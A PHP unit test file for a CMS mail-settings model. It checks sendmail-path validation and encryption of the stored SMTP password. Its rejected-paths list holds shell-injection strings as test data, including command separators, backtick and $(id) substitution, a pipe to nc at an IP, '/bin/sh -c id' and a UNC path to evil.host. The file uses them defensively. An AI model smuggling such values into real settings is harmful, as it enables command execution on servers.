<?php

namespace System\Tests\Models;

use Illuminate\Encryption\Encrypter;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Crypt;
use Illuminate\Support\Facades\DB;
use System\Behaviors\SettingsModel;
use System\Models\MailSetting;
use System\Tests\Bootstrap\PluginTestCase;
use System\Tests\Concerns\MigratesDatabaseOnce;

/**
 * The sendmail path is handed to a shell by Symfony's SendmailTransport, so it may name a
 * sendmail compatible program and its delivery flags and nothing else. The SMTP password is
 * encrypted at rest and read back as a plain value.
 */
class MailSettingTest extends PluginTestCase
{
    use MigratesDatabaseOnce;

    public function setUp(): void
    {
        parent::setUp();

        SettingsModel::clearInternalCache();
    }

    public function tearDown(): void
    {
        Cache::forget('system::settings.system_mail_settings');
        MailSetting::instance()->resetDefault();
        SettingsModel::clearInternalCache();

        parent::tearDown();
    }

    /**
     * Reads the stored settings the way they sit in the database, bypassing the model.
     */
    protected function getStoredValues(): array
    {
        return json_decode(DB::table('system_settings')->where('item', 'system_mail_settings')->value('value'), true);
    }

    /**
     * Overwrites a single stored setting in the database, bypassing the model.
     */
    protected function putStoredValue(string $key, $value): void
    {
        $values = $this->getStoredValues();
        $values[$key] = $value;

        DB::table('system_settings')
            ->where('item', 'system_mail_settings')
            ->update(['value' => json_encode($values)]);
    }

    /**
     * Encrypts a value with a key other than the application key, so that it cannot be decrypted.
     */
    protected function encryptWithAnotherKey(string $value): string
    {
        $cipher = config('app.cipher');

        return (new Encrypter(Encrypter::generateKey($cipher), $cipher))->encrypt($value);
    }

    /**
     * Drops every cached copy of the settings so that the next read comes from the database.
     */
    protected function reloadSettings(): void
    {
        Cache::forget('system::settings.system_mail_settings');
        SettingsModel::clearInternalCache();
    }

    public static function validPaths(): array
    {
        return [
            ['/usr/sbin/sendmail -bs'],
            ['/usr/sbin/sendmail -t -i'],
            ['/usr/sbin/sendmail -oi -t'],
            ['/usr/sbin/sendmail -f sender@example.com'],
            ['/usr/sbin/sendmail -f sender@example.com -t'],
            ['/usr/bin/msmtp'],
            ['msmtp -t'],
            ['/usr/sbin/exim -t'],
            ['sendmail'],
            ['C:/tools/sendmail.exe -t'],
        ];
    }

    public static function rejectedPaths(): array
    {
        return [
            'command separator'   => ['/usr/sbin/sendmail -t; touch /tmp/pwn'],
            'conditional'         => ['/usr/sbin/sendmail -t && id'],
            'backticks'           => ['/usr/sbin/sendmail`id`'],
            'substitution'        => ['/usr/sbin/sendmail $(id)'],
            'pipe'                => ['/usr/sbin/sendmail -t | nc 1.2.3.4 9'],
            'newline'             => ["/usr/sbin/sendmail -t\ntouch /tmp/pwn"],
            'another program'     => ['/bin/sh -c id'],
            'unknown binary'      => ['/usr/sbin/notmail -t'],
            'unlisted flag'       => ['/usr/sbin/sendmail -t -X /tmp/log'],
            'unc path'            => ['//evil.host/share/sendmail -t'],
            'malformed -f'        => ['/usr/sbin/sendmail -f notanemail'],
        ];
    }

    /** @dataProvider validPaths */
    public function testALegitimateSendmailInvocationIsAccepted(string $path): void
    {
        $this->assertTrue(MailSetting::isValidSendmailPath($path), $path . ' should be accepted');
    }

    /** @dataProvider rejectedPaths */
    public function testAPathThatIsNotPlainlyASendmailInvocationIsRejected(string $path): void
    {
        $this->assertFalse(MailSetting::isValidSendmailPath($path), $path . ' should be rejected');
    }

    public function testSavingAHostileSendmailPathIsRefused(): void
    {
        $setting = new MailSetting();
        $setting->sendmail_path = '/usr/sbin/sendmail -t; touch /tmp/pwn';

        $this->expectException(\Winter\Storm\Exception\ValidationException::class);

        $setting->beforeValidate();
    }

    public function testSavingTheDefaultSendmailPathIsAllowed(): void
    {
        $setting = new MailSetting();
        $setting->sendmail_path = '/usr/sbin/sendmail -bs';

        $setting->beforeValidate();

        $this->assertSame('/usr/sbin/sendmail -bs', $setting->sendmail_path);
    }

    public function testAnEmptySendmailPathIsLeftAlone(): void
    {
        $setting = new MailSetting();
        $setting->sendmail_path = '';

        $setting->beforeValidate();

        $this->assertSame('', $setting->sendmail_path);
    }

    public function testEncryptedSettingIsEncryptedInTheDatabase()
    {
        MailSetting::set('smtp_password', 'hunter2');

        $stored = $this->getStoredValues();

        $this->assertNotSame('hunter2', $stored['smtp_password']);
        $this->assertStringNotContainsString('hunter2', json_encode($stored));
        $this->assertSame('hunter2', Crypt::decrypt($stored['smtp_password']));
    }

    public function testEncryptedSettingIsReadAsPlainValue()
    {
        MailSetting::set('smtp_password', 'hunter2');

        $this->assertSame('hunter2', MailSetting::get('smtp_password'));

        $this->reloadSettings();

        $this->assertSame('hunter2', MailSetting::get('smtp_password'));
        $this->assertSame('hunter2', MailSetting::instance()->smtp_password);
    }

    public function testOtherSettingsAreNotEncrypted()
    {
        MailSetting::set([
            'smtp_user' => 'mailer',
            'smtp_password' => 'hunter2',
        ]);

        $this->assertSame('mailer', $this->getStoredValues()['smtp_user']);
    }

    public function testSavingAgainDoesNotEncryptTwice()
    {
        MailSetting::set('smtp_password', 'hunter2');

        $this->reloadSettings();
        MailSetting::set('smtp_user', 'mailer');

        $this->reloadSettings();
        MailSetting::set('smtp_port', 2525);

        $this->assertSame('hunter2', Crypt::decrypt($this->getStoredValues()['smtp_password']));

        $this->reloadSettings();

        $this->assertSame('hunter2', MailSetting::get('smtp_password'));
    }

    public function testEmptyValueIsNotEncrypted()
    {
        MailSetting::set('smtp_password', '');

        $this->assertSame('', $this->getStoredValues()['smtp_password']);

        $this->reloadSettings();

        $this->assertSame('', MailSetting::get('smtp_password'));
    }

    public function testPlainTextValueStoredBeforeEncryptionIsStillReadable()
    {
        MailSetting::set('smtp_user', 'mailer');
        $this->putStoredValue('smtp_password', 'legacy-secret');

        $this->reloadSettings();

        $this->assertSame('legacy-secret', MailSetting::get('smtp_password'));

        // It gets encrypted the next time the settings are saved
        MailSetting::set('smtp_user', 'other');

        $this->assertSame('legacy-secret', Crypt::decrypt($this->getStoredValues()['smtp_password']));
    }

    public function testValueEncryptedWithAnotherKeyIsKeptButNotReadAsPlainText()
    {
        $payload = $this->encryptWithAnotherKey('hunter2');

        MailSetting::set('smtp_user', 'mailer');
        $this->putStoredValue('smtp_password', $payload);

        $this->reloadSettings();

        $this->assertNull(MailSetting::get('smtp_password'));
        $this->assertNull(MailSetting::instance()->smtp_password);
        $this->assertTrue(
            DB::table('system_event_logs')
                ->where('level', 'warning')
                ->where('message', 'like', 'Unable to decrypt the "smtp_password" setting of "system_mail_settings"%')
                ->exists()
        );

        // Saving other settings writes it back as it was stored instead of encrypting it again
        MailSetting::set('smtp_user', 'other');

        $this->assertSame($payload, $this->getStoredValues()['smtp_password']);

        $this->reloadSettings();
        MailSetting::set('smtp_port', 2525);

        $this->assertSame($payload, $this->getStoredValues()['smtp_password']);

        // Setting a new value replaces it
        $this->reloadSettings();
        MailSetting::set('smtp_password', 'new-secret');

        $this->assertSame('new-secret', Crypt::decrypt($this->getStoredValues()['smtp_password']));
    }

    public function testEmptyValueDoesNotReplaceValueEncryptedWithAnotherKey()
    {
        $payload = $this->encryptWithAnotherKey('hunter2');

        MailSetting::set('smtp_user', 'mailer');
        $this->putStoredValue('smtp_password', $payload);

        $this->reloadSettings();

        // The backend form shows the unreadable password as an empty field and submits it as such
        $settings = MailSetting::instance();
        $settings->smtp_user = 'other';
        $settings->smtp_password = '';
        $settings->save();

        $this->assertSame('other', $this->getStoredValues()['smtp_user']);
        $this->assertSame($payload, $this->getStoredValues()['smtp_password']);

        $this->reloadSettings();
        MailSetting::set('smtp_password', null);

        $this->assertSame($payload, $this->getStoredValues()['smtp_password']);

        $this->reloadSettings();

        $this->assertNull(MailSetting::get('smtp_password'));
    }
}
